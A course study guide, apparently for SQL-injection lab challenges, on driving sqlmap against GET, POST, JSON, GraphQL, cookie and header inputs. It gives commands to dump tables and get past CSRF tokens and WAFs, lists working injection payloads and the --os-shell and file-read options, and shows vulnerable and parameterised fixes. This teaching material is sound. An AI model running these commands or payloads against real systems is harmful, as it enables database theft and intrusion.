# sqlmap

Automates detection and extraction. Great to confirm and dump; still learn the manual technique
(write-ups ask *why*, and custom oracles sometimes beat sqlmap).

**The whole trick: sqlmap must send exactly the request the browser sends**, with a marker on the
input to attack. Everything below is about building that request for each kind of input.

---

## Step 1 — see the real request (F12)

Do the action once in the browser (search, log in, submit), then **F12 → Network** → click the
request:
- **Headers** tab: method (GET/POST) and URL, `Content-Type`, `Cookie`.
- **Payload / Request** tab: the body and the **field names** (`username=…&password=…`, or JSON).

That tells you which row of step 2 to use.

## Step 2 — point sqlmap at the input

| The input is… | Command |
|---|---|
| a URL parameter `?q=` | `sqlmap -u "$T/search?q=a" --batch` |
| part of the path `/photo/1` | `sqlmap -u "$T/photo/1*" --batch` (`*` = inject here) |
| a **POST form** (login, search, signup) | `sqlmap -u "$T/login" --data "username=a&password=b" -p username --batch` |
| a form and you don't know the field names | `sqlmap -u "$T/login" --forms --batch` (parses the page's `<form>`s and tests each) |
| you don't know where the inputs are at all | `sqlmap -u "$T/" --crawl=2 --forms --batch` (follows links 2 deep, tests every param + form it finds; misses JS-only/API routes) |
| a **JSON** body | `sqlmap -u "$T/api/login" --data '{"username":"a*","password":"b"}' --batch` |
| **GraphQL** | `sqlmap -u "$T/graphql" --data '{"query":"query($t:String!){search(term:$t){name}}","variables":{"t":"a*"}}' --batch` |
| a page that needs you **logged in** | add `--cookie "session=<value from F12 → Application/Storage → Cookies>"` |
| a **cookie** value itself | `sqlmap -u "$T/" --cookie "id=1*" --level 2 --batch` |
| a **header** (`X-Forwarded-For`, `User-Agent`, …) | `sqlmap -u "$T/" -H "X-Forwarded-For: 1*" --batch` |
| anything complicated (many headers, tokens) | save the raw request to a file and use `-r` (below) |

`-p <name>` = only test that parameter (faster, and keeps sqlmap away from e.g. the CSRF token).
`*` = put the payload exactly here (path, JSON, header, cookie).

### Login forms, step by step

```bash
# 1. F12 shows: POST /login   body: username=a&password=b   (after a failed login: "Invalid credentials")
sqlmap -u "$T/login" --data "username=a&password=b" -p username --batch \
       --not-string "Invalid credentials"           # tells sqlmap what a FALSE answer looks like
# 2. found it?  → enumerate (step 4), e.g. dump the users table
sqlmap -u "$T/login" --data "username=a&password=b" -p username --batch -T users --dump
```
Things that make logins different:
- **True/false must be visible.** A successful login usually redirects (302) to `/dashboard`;
  a failed one shows "Invalid". Tell sqlmap: `--not-string 'Invalid'` (text only on failure) or
  `--string 'Logout'` (text only on success). If it asks *"got a 302 redirect… follow?"*, answer
  **yes** (default with `--batch`).
- **CSRF token in the form** (`<input type=hidden name=csrf_token>`): add
  `--csrf-token csrf_token --csrf-url "$T/login"` so it fetches a fresh token for every request.
- **Test the password field too**: `-p password`, or both: `-p "username,password"`.
- sqlmap **dumps** the users table; it does not log you in. Use the dumped password (or crack the
  hash: [credential-storage](../03-auth/credential-storage.md)), or do the manual bypass
  `admin'-- -` ([auth-bypass](../06-sqli/auth-bypass.md)) once sqlmap confirmed the field is injectable.
- Lockout / rate limit after N failures? `--delay 1` and `--technique` to cut requests.

### Saving a raw request (`-r`) — works for everything

Burp: right-click the request → *Copy to file* / *Save item*. Without Burp, copy the request from
F12 (Headers → *Raw*) into `req.txt`:
```http
POST /login HTTP/1.1
Host: sqli1.chal.deti:8030
Content-Type: application/x-www-form-urlencoded
Cookie: session=abc

username=a*&password=b
```
```bash
sqlmap -r req.txt --batch          # * marks where to inject; without * it tests every parameter
```

## Step 3 — read the result

```
Parameter: q (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: q=a' UNION ALL SELECT 30,CONCAT(CONCAT('qxbxq','…'),'qzzbq'),30-- wzJn
back-end DBMS: SQLite
```
| Line | Meaning |
|---|---|
| `Parameter: q (GET)` | the injectable input |
| `Type:` | technique(s) that work: `boolean-based blind`, `error-based`, `UNION query`, `time-based blind`, `stacked queries` |
| `Payload:` | a working payload — copy it to the browser to see it yourself / for the write-up (`qxbxq…qzzbq` are just sqlmap's markers) |
| `back-end DBMS:` | the database → which [cheat sheet](../06-sqli/dbms-cheatsheet.md) column to use manually |

`[WARNING] parameter 'x' does not seem to be injectable` everywhere → see step 5.

## Step 4 — walk the schema (same order as by hand)

Re-run the **same command** + one of these (sqlmap remembers what it found, so it's fast):
```bash
--current-db                         # database name (MySQL/Postgres; SQLite has none)
--tables                             # all tables           → pick T
-T vault --columns                   # columns of T         → pick C
-T vault -C secret --dump            # the data
--dump-all --exclude-sysdbs          # or: everything at once
--sql-query "SELECT secret FROM vault"   # any query
--sql-shell                          # interactive SQL prompt
```
Add `-D appdb` for MySQL/Postgres when there are several databases (`--dbs` lists them).
Results are also saved in `~/.local/share/sqlmap/output/<host>/` (`log`, `dump/<db>/<table>.csv`).

## Step 5 — not found? (what you see → what to add)

| You see | Add / do |
|---|---|
| `does not seem to be injectable` on a field you *know* breaks with `'` | `--level 3 --risk 2` (more payloads, OR-based), `--dbms sqlite` |
| it can't tell TRUE from FALSE (blind/count pages) | `--string '1 file'` / `--not-string 'No results'` / `--code 200` / `--text-only` |
| your context is unusual (inside `LIKE '%…%'`, `VALUES ('…', …)`, parentheses) | `--prefix "%'" --suffix "-- -"` (INSERT: `--prefix "x'," --suffix ")-- -"`) |
| it only finds time-based and it's slow | `--technique T --time-sec 1 --threads 1` |
| the result shows on **another** page (stored, guestbook) | `--second-url "$T/guestbook"` |
| WAF / "blocked" / filtered keywords | `--tamper space2comment,between,randomcase` ([cmdi-waf-evasion](../05-injection/cmdi-waf-evasion.md) for ideas) |
| you changed something and it keeps old results | `--flush-session` |
| you want to see what it sends | `-v 3` (payloads) or `--proxy http://127.0.0.1:8080` (watch in Burp) |
| redirect loops / logged out mid-scan | `--cookie` fresh session, `--ignore-redirects`, or `-p` so it doesn't fuzz the session cookie |

## Step 6 — explain what sqlmap did (write-up / exam)

"sqlmap found it" is not an answer. Take the `Type:` and `Payload:` lines and translate them:

| `Type:` | Explain it as | What the payload does | Manual playbook |
|---|---|---|---|
| boolean-based blind | the page differs between a true and a false condition, so each request answers one yes/no question; data is read bit by bit | `id=1 AND 7672=7672` (true, normal page) vs `AND 7672=7673` (false, different page); then `AND ASCII(SUBSTR((SELECT …),1,1))>64` | [boolean-blind](../06-sqli/boolean-blind.md) |
| time-based blind | nothing visible changes, so the "yes" is a delay the DB adds on purpose | `AND SLEEP(5)` / SQLite `RANDOMBLOB(500000000)` (heavy CPU = slow) / `pg_sleep` | [time-blind](../06-sqli/time-blind.md) |
| error-based | the DB error message is shown, and a function that fails *with your data in the message* leaks it | `AND updatexml(1,CONCAT(0x7e,(SELECT …)),1)` → `XPATH syntax error: '~data'` | [error-based](../06-sqli/error-based.md) |
| UNION query | the query's results are printed, so a second `SELECT` appended with `UNION` (same column count) prints your data | `UNION ALL SELECT NULL,CONCAT('qxbxq',…,'qzzbq'),NULL--` (the `q…q` strings are just sqlmap's markers to find the output) | [union-based](../06-sqli/union-based.md) |
| stacked queries | the driver runs several statements separated by `;` → you can run `INSERT`/`UPDATE`/`DROP` too | `; SELECT SLEEP(5)--` | — |

**Write-up template** (fill from the sqlmap output):
> The `q` parameter of `GET /search` is concatenated into an SQLite query (CWE-89). sqlmap
> confirmed a UNION injection with 3 columns: `q=a' UNION ALL SELECT NULL,<expr>,NULL--`. The `'`
> closes the string literal, `UNION SELECT` appends our own row and `--` comments out the rest. We
> listed the tables from `sqlite_master` and read `vault.secret`.
> **Fix**: parameterised query (`cursor.execute("… WHERE name LIKE ?", (f"%{q}%",))`).

**Why SQLi happens (every time)**: the program builds the SQL text by gluing user input into it,
so the input is parsed as SQL code.
```python
db.execute(f"SELECT * FROM products WHERE name LIKE '%{q}%'")            # vulnerable: q becomes code
db.execute("SELECT * FROM products WHERE name LIKE ?", (f"%{q}%",))      # fixed: q is only data
```
```php
$db->query("SELECT * FROM users WHERE id = " . $_GET['id']);             // vulnerable
$st = $pdo->prepare("SELECT * FROM users WHERE id = ?"); $st->execute([$_GET['id']]);   // fixed
```
Defence in depth: least-privilege DB user (no `FILE`, no access to other schemas), generic error
pages, input type validation (`int(id)`), WAF only as an extra layer. Identifiers (table/column
names) can't be parameters → map them through an allowlist ([file-read-write](../06-sqli/file-read-write.md)).

**When sqlmap is not enough** (explain why in the write-up):
- the injected value lands in an **identifier** (table/column name) → sqli8 ([file-read-write](../06-sqli/file-read-write.md))
- the data only leaves through **another channel** (the app fetches a URL, sends mail, writes a file)
  → [out-of-band](../06-sqli/out-of-band.md) / `INTO OUTFILE`
- the result shows on a **different page** later → `--second-url`
- a custom yes/no signal sqlmap can't see (e.g. a count in an image) → the repo scripts with
  `--true-regex`

## Options reference

| Option | Use |
|---|---|
| `--technique=BEUSTQ` | Boolean, Error, Union, Stacked, Time, inline Query — restrict to what fits |
| `--dbms sqlite\|mysql\|postgresql\|mssql` | skip fingerprinting |
| `--level 1-5 --risk 1-3` | how many places/payloads (level ≥2 cookies, ≥3 User-Agent/Referer, 5 Host) |
| `--batch` | take the default answer for every question |
| `--threads 5` | parallel requests (not with time-based) |
| `--os-shell` / `--file-read /flag/flag` / `--file-write` | when privileges allow ([file-read-write](../06-sqli/file-read-write.md)) |

Course mapping: sqli1 `--data` login (`-p username`), sqli2 `--technique E`, sqli3 `"/photo/1*"`
`--technique U`, sqli4 `?q=` (found UNION, 3 cols) / `--technique B --string ' file'`, sqli5
`--technique B --string`, sqli6 `--data` INSERT `--technique T` (may need `--prefix`), sqli7 `"/l/688*"`
(boolean/time/UNION all found — no OOB needed), sqli8 needs
manual work.
